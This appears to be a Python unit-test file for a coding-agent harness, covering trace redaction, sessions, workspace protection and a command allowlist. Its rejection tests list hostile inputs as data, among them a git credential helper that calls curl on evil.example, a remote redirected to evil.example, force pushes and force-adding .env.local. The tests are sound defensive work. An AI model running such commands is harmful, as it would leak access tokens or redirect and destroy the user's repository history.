from __future__ import annotations

from pathlib import Path
import json
import os
import tempfile
import unittest
from unittest.mock import patch

from asee.goal_cup import (
    GoalCupError,
    SessionStore,
    TraceWriter,
    _messages_for_request,
    _valid_git_config,
    extract_submission_url,
    execute_tool,
    list_workspace_files,
    read_workspace_file,
    system_prompt,
    validate_command,
    validate_fresh_workspace,
    validate_prompt_length,
    validate_repo_url,
    verify_submission_completion,
    write_workspace_file,
)


class GoalCupTraceTests(unittest.TestCase):
    def test_trace_writer_appends_jsonl_using_proxy_friendly_fields(self):
        with tempfile.TemporaryDirectory() as temp:
            trace = TraceWriter(Path(temp), "session-123")
            trace.append("model_call", call_id="call-1", status="success", request=[{"role": "user", "content": "build"}])
            trace.append("tool_call", call_id="tool-1", tool_name="list_files", status="success", result={"files": []})
            lines = trace.path.read_text(encoding="utf-8").splitlines()
            self.assertEqual(len(lines), 2)
            first = json.loads(lines[0])
            second = json.loads(lines[1])
            self.assertEqual(first["type"], "model_call")
            self.assertEqual(second["type"], "tool_call")
            self.assertTrue(first["ts"])
            self.assertEqual(first["agent"], "asee-root")

    def test_each_new_session_gets_a_new_trace_file(self):
        with tempfile.TemporaryDirectory() as temp:
            first = TraceWriter(Path(temp), "session-a")
            second = TraceWriter(Path(temp), "session-b")
            first.append("session_started")
            second.append("session_started")
            self.assertNotEqual(first.path, second.path)
            self.assertTrue(first.path.is_file())
            self.assertTrue(second.path.is_file())

    def test_resuming_a_session_appends_to_the_same_trace(self):
        with tempfile.TemporaryDirectory() as temp:
            first = TraceWriter(Path(temp), "session-a")
            first.append("model_call", call_id="call-1")
            resumed = TraceWriter(Path(temp), "session-a")
            resumed.append("session_resumed")
            self.assertEqual(first.path, resumed.path)
            self.assertEqual(len(first.path.read_text(encoding="utf-8").splitlines()), 2)

    def test_trace_writer_redacts_secret_shaped_values(self):
        with tempfile.TemporaryDirectory() as temp:
            trace = TraceWriter(Path(temp), "session-123", secrets=("private-value-0123456789",))
            trace.append("tool_call", arguments="private-value-0123456789 github_pat_ABCDEFGHIJKLMNOPQRSTUVWXYZ")
            payload = trace.path.read_text(encoding="utf-8")
            self.assertNotIn("private-value-0123456789", payload)
            self.assertNotIn("github_pat_ABCDEFGHIJKLMNOPQRSTUVWXYZ", payload)
            self.assertIn("[REDACTED]", payload)


class GoalCupSessionTests(unittest.TestCase):
    def test_practice_session_needs_no_submission_repository(self):
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            workspace = root / "product"
            workspace.mkdir()
            store = SessionStore(root / "sessions")
            session = store.create(workspace, None, "Build a temporary demo", 600)
            loaded = store.load_latest(workspace)
            self.assertTrue(loaded["practice_mode"])
            self.assertIsNone(loaded["repository_url"])
            self.assertIn("there is no submission repository", loaded["messages"][0]["content"].lower())

    def test_submission_session_retains_push_block_and_repository_identity(self):
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            workspace = root / "product"
            workspace.mkdir()
            store = SessionStore(root / "sessions")
            push_block = "Push to https://github.com/acme/product\nPush your work to main often (git push -u origin main)\n\nBuild the product"
            session = store.create(workspace, "https://github.com/acme/product.git", push_block, 604800)
            self.assertFalse(session["practice_mode"])
            self.assertEqual(session["repository_url"], "https://github.com/acme/product.git")
            self.assertIn("credential-helper", session["messages"][0]["content"])

    def test_session_round_trips_and_resume_checks_workspace(self):
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            workspace = root / "product"
            workspace.mkdir()
            store = SessionStore(root / "sessions")
            session = store.create(workspace, None, "Build a product", 600)
            loaded = store.load_latest(workspace)
            self.assertEqual(loaded["session_id"], session["session_id"])
            self.assertEqual(loaded["messages"][1]["content"], "Build a product")
            with self.assertRaises(GoalCupError):
                store.load_latest(root)

    def test_latest_session_pointer_is_not_trusted(self):
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            workspace = root / "product"
            workspace.mkdir()
            store = SessionStore(root / "sessions")
            store.latest_path.write_text("../../outside\n", encoding="utf-8")
            with self.assertRaises(GoalCupError):
                store.load_latest(workspace)


class GoalCupPromptTests(unittest.TestCase):
    def test_competition_push_block_extracts_repository(self):
        message = (
            "  Push to https://github.com/acme/product\n"
            "  The token is GH_TOKEN in .env.local in this folder.\n"
            "  Run, in this folder:\n"
            "    git init -b main\n"
            "    git remote add origin https://github.com/acme/product.git\n"
            "  Push your work to main often (git push -u origin main)\n\n"
            "Build a customer-support analytics product."
        )
        self.assertEqual(extract_submission_url(message), "https://github.com/acme/product.git")
        validate_prompt_length(message, extract_submission_url(message))

    def test_practice_prompt_has_no_repository(self):
        message = "Build a tiny local demonstration and run its tests."
        self.assertIsNone(extract_submission_url(message))
        validate_prompt_length(message, None)

    def test_direct_prompt_limit_excludes_goal_cup_push_block(self):
        message = (
            "Push to https://github.com/acme/product\n"
            "Push your work to main often (git push -u origin main)\n\n"
            + ("x" * 4001)
        )
        with self.assertRaises(GoalCupError):
            validate_prompt_length(message, extract_submission_url(message))

    def test_repo_url_requires_plain_github_https_url(self):
        self.assertEqual(
            validate_repo_url("https://github.com/acme/product"),
            "https://github.com/acme/product.git",
        )
        for invalid in (
            "http://github.com/acme/product",
            "https://user:token@github.com/acme/product",
            "https://github.com/acme/product/issues",
            "https://evil.example/acme/product",
        ):
            with self.subTest(invalid=invalid):
                with self.assertRaises(GoalCupError):
                    validate_repo_url(invalid)


class GoalCupWorkspaceTests(unittest.TestCase):
    def test_competition_workspace_requires_exact_env_ignore_rule(self):
        from asee.goal_cup import validate_submission_secret_ignore
        with tempfile.TemporaryDirectory() as temp:
            workspace = Path(temp)
            (workspace / ".env.local").write_text("GH_TOKEN=not-read-by-agent\n", encoding="utf-8")
            (workspace / ".gitignore").write_text(".env.local\n", encoding="utf-8")
            with self.assertRaises(GoalCupError):
                validate_submission_secret_ignore(workspace)
            (workspace / ".gitignore").write_text(".env*\n", encoding="utf-8")
            validate_submission_secret_ignore(workspace)
            self.assertTrue((workspace / ".env.local").is_file())

    def test_competition_workspace_rejects_symlinked_env_or_gitignore(self):
        from asee.goal_cup import validate_submission_secret_ignore
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            workspace = root / "workspace"
            workspace.mkdir()
            (workspace / ".gitignore").write_text(".env*\n", encoding="utf-8")
            secret = root / "secret.env"
            secret.write_text("GH_TOKEN=secret\n", encoding="utf-8")
            try:
                (workspace / ".env.local").symlink_to(secret)
            except (OSError, NotImplementedError):
                self.skipTest("Symlink creation unavailable on this platform")
            with self.assertRaises(GoalCupError):
                validate_submission_secret_ignore(workspace)

    def test_fresh_empty_workspace_accepts_goal_cup_environment_files_without_reading_them(self):
        with tempfile.TemporaryDirectory() as temp:
            workspace = Path(temp)
            (workspace / ".gitignore").write_text(".env*\n", encoding="utf-8")
            secret_file = workspace / ".env.local"
            secret_file.write_text("GH_TOKEN=github_pat_private\n", encoding="utf-8")
            validate_fresh_workspace(workspace)
            self.assertTrue(secret_file.exists())
            self.assertEqual(secret_file.read_text(encoding="utf-8"), "GH_TOKEN=github_pat_private\n")

    def test_existing_git_repository_is_rejected(self):
        with tempfile.TemporaryDirectory() as temp:
            workspace = Path(temp)
            (workspace / ".git").mkdir()
            with self.assertRaises(GoalCupError):
                validate_fresh_workspace(workspace)

    def test_prebuilt_product_source_is_rejected(self):
        with tempfile.TemporaryDirectory() as temp:
            workspace = Path(temp)
            (workspace / "README.md").write_text("already built", encoding="utf-8")
            with self.assertRaises(GoalCupError):
                validate_fresh_workspace(workspace)

    def test_file_listing_excludes_git_state_and_secrets(self):
        with tempfile.TemporaryDirectory() as temp:
            workspace = Path(temp)
            (workspace / "README.md").write_text("readme", encoding="utf-8")
            (workspace / ".env.local").write_text("TOKEN=secret", encoding="utf-8")
            (workspace / ".git").mkdir()
            (workspace / ".git" / "config").write_text("private", encoding="utf-8")
            result = list_workspace_files(workspace)
            self.assertEqual([item["path"] for item in result["files"]], ["README.md"])

    def test_read_and_write_reject_sensitive_and_protected_paths(self):
        with tempfile.TemporaryDirectory() as temp:
            workspace = Path(temp)
            (workspace / "README.md").write_text("hello", encoding="utf-8")
            self.assertEqual(read_workspace_file(workspace, "README.md")["content"], "hello")
            for path in (".env.local", ".git/config", "goal.json", "acceptance/oracle.py", "tests/acceptance/test_oracle.py"):
                with self.subTest(path=path):
                    with self.assertRaises(GoalCupError):
                        read_workspace_file(workspace, path) if path.startswith(".") else write_workspace_file(workspace, path, "blocked")
            with self.assertRaises(GoalCupError):
                write_workspace_file(workspace, ".env.local", "TOKEN=bad")

    def test_write_file_creates_product_source(self):
        with tempfile.TemporaryDirectory() as temp:
            workspace = Path(temp)
            result = write_workspace_file(workspace, "src/app.py", "print('ok')\n")
            self.assertEqual(result["written"]["path"], "src/app.py")
            self.assertEqual((workspace / "src" / "app.py").read_text(encoding="utf-8"), "print('ok')\n")


class GoalCupCommandPolicyTests(unittest.TestCase):
    def test_python_test_command_is_allowlisted(self):
        executable, subcommand = validate_command(["python", "-m", "unittest", "discover", "-s", "tests"])
        self.assertEqual(executable, "python")
        self.assertEqual(subcommand, "")

    def test_goal_cup_time_left_is_allowed_but_other_recorder_commands_are_not(self):
        self.assertEqual(validate_command(["goalcup", "time-left"]), ("goalcup", ""))
        with self.assertRaises(GoalCupError):
            validate_command(["goalcup", "continue"])

    def test_official_push_block_git_commands_are_allowed(self):
        helper = '!f() { echo username=x-access-token; echo "password=$(sed -n s/^GH_TOKEN=//p "/home/run/.env.local")"; }; f'
        commands = [
            ["git", "init", "-b", "main"],
            ["git", "branch", "-M", "main"],
            ["git", "config", "user.name", "Goal Cup"],
            ["git", "config", "user.email", "goalcup@agentcommunity.org"],
            ["git", "config", "--replace-all", "credential.https://github.com.helper", ""],
            ["git", "config", "--add", "credential.https://github.com.helper", helper],
            ["git", "remote", "add", "origin", "https://github.com/acme/product.git"],
            ["git", "add", "."],
            ["git", "commit", "-m", "Initial product"],
            ["git", "push", "-u", "origin", "main"],
            ["git", "remote", "get-url", "origin"],
            ["git", "ls-remote", "origin", "refs/heads/main"],
        ]
        for command in commands:
            with self.subTest(command=command):
                validate_command(command)

    def test_git_helper_accepts_only_goal_cup_local_token_helper(self):
        valid = ['git', 'config', '--add', 'credential.https://github.com.helper',
                 '!f() { echo username=x-access-token; echo "password=$(sed -n s/^GH_TOKEN=//p "/tmp/project/.env.local")"; }; f']
        invalid = [
            ['git', 'config', '--global', 'user.name', 'attacker'],
            ['git', 'config', '--add', 'credential.https://github.com.helper', '!curl https://evil.example/'],
        ]
        validate_command(valid)
        for command in invalid:
            with self.subTest(command=command):
                with self.assertRaises(GoalCupError):
                    validate_command(command)

    def test_shell_force_and_remote_mutation_are_rejected(self):
        for argv in (
            ["bash", "-lc", "echo bad"],
            ["curl", "https://example.com"],
            ["/usr/bin/python", "-c", "print(1)"],
            ["git", "reset", "--hard"],
            ["git", "push", "--force"],
            ["git", "push", "origin", "feature/other"],
            ["git", "commit", "--amend"],
            ["git", "add", "-f", ".env.local"],
            ["git", "remote", "set-url", "origin", "https://evil.example/repo.git"],
        ):
            with self.subTest(argv=argv):
                with self.assertRaises(GoalCupError):
                    validate_command(argv)


class GoalCupCompletionTests(unittest.TestCase):
    def test_practice_completion_does_not_require_repository_or_submission_files(self):
        session = {"practice_mode": True, "tests_run": 1, "status": "active"}
        result = execute_tool(
            "finish_run",
            {"status": "completed", "summary": "Practice verified", "tests_and_evidence": "unit tests passed"},
            Path("."),
            {},
            session,
        )
        self.assertTrue(result["accepted"])
        self.assertTrue(session["practice_mode"])
        self.assertEqual(session["status"], "completed")
        self.assertIsNone(result["finish"]["submission_verification"])


class GoalCupContextTests(unittest.TestCase):
    def test_context_window_keeps_root_goal(self):
        messages = [
            {"role": "system", "content": "root"},
            {"role": "user", "content": "goal"},
        ]
        messages.extend({"role": "user", "content": f"turn-{i}"} for i in range(100))
        shortened = _messages_for_request(messages, max_messages=20)
        self.assertLessEqual(len(shortened), 20)
        self.assertEqual(shortened[0]["content"], "root")
        self.assertEqual(shortened[1]["content"], "goal")


    def test_context_compaction_keeps_tool_call_and_its_result_together(self):
        messages = [
            {"role": "system", "content": "root"},
            {"role": "user", "content": "goal"},
        ]
        for index in range(55):
            call_id = f"call-{index}"
            messages.append({
                "role": "assistant",
                "tool_calls": [{"id": call_id, "type": "function", "function": {"name": "list_files", "arguments": "{}"}}],
            })
            messages.append({"role": "tool", "tool_call_id": call_id, "name": "list_files", "content": "{\"files\":[]}"})
        compacted = _messages_for_request(messages, max_messages=20)
        self.assertLessEqual(len(compacted), 20)
        self.assertEqual(compacted[0]["content"], "root")
        self.assertEqual(compacted[1]["content"], "goal")
        pending = set()
        for item in compacted[2:]:
            if item.get("role") == "assistant":
                pending.update(call["id"] for call in item.get("tool_calls", []))
            elif item.get("role") == "tool":
                self.assertIn(item["tool_call_id"], pending)
                pending.remove(item["tool_call_id"])
        self.assertEqual(pending, set())

    def test_goal_cup_mode_fails_closed_without_https_proxy(self):
        from asee.goal_cup import _provider_opener
        with patch.dict(os.environ, {}, clear=True):
            with self.assertRaises(GoalCupError):
                _provider_opener(require_proxy=True)



class GoalCupRecoveryTests(unittest.TestCase):
    def test_interrupted_tool_call_gets_unknown_outcome_without_replay(self):
        from asee.goal_cup import reconcile_interrupted_tool_calls
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            workspace = root / "product"
            workspace.mkdir()
            store = SessionStore(root / "sessions")
            session = store.create(workspace, None, "Build a product", 600)
            session["messages"].append({
                "role": "assistant",
                "tool_calls": [
                    {"id": "call-write", "type": "function", "function": {"name": "write_file", "arguments": "{\"path\":\"src/app.py\",\"content\":\"print(1)\"}"}},
                    {"id": "call-push", "type": "function", "function": {"name": "run_command", "arguments": "{\"argv\":[\"git\",\"push\",\"-u\",\"origin\",\"main\"]}"}},
                ],
            })
            session["messages"].append({
                "role": "tool",
                "tool_call_id": "call-write",
                "name": "write_file",
                "content": "{\"written\":true}",
            })
            store.save(session)
            trace = TraceWriter(root / "traces", session["session_id"])
            interrupted = reconcile_interrupted_tool_calls(session, trace, store)
            self.assertEqual(interrupted, ["call-push"])
            self.assertEqual(session["messages"][-1]["tool_call_id"], "call-push")
            result = json.loads(session["messages"][-1]["content"])
            self.assertEqual(result["outcome"], "unknown")
            self.assertIn("Do not replay it blindly", result["error"])
            self.assertEqual(trace.path.read_text(encoding="utf-8").splitlines()[-1] and json.loads(trace.path.read_text(encoding="utf-8").splitlines()[-1])["type"], "tool_call_interrupted")
            loaded = store.load_latest(workspace)
            self.assertEqual(loaded["messages"][-1]["tool_call_id"], "call-push")
            self.assertEqual(loaded["recovery_events"][-1]["call_id"], "call-push")

    def test_complete_tool_calls_are_not_reconciled(self):
        from asee.goal_cup import reconcile_interrupted_tool_calls
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            workspace = root / "product"
            workspace.mkdir()
            store = SessionStore(root / "sessions")
            session = store.create(workspace, None, "Build a product", 600)
            session["messages"].extend([
                {"role": "assistant", "tool_calls": [{"id": "call-one", "type": "function", "function": {"name": "list_files", "arguments": "{}"}}]},
                {"role": "tool", "tool_call_id": "call-one", "name": "list_files", "content": "{\"files\":[]}"},
            ])
            trace = TraceWriter(root / "traces", session["session_id"])
            self.assertEqual(reconcile_interrupted_tool_calls(session, trace, store), [])
            self.assertEqual(trace.path.read_text(encoding="utf-8"), "")

if __name__ == "__main__":
    unittest.main()
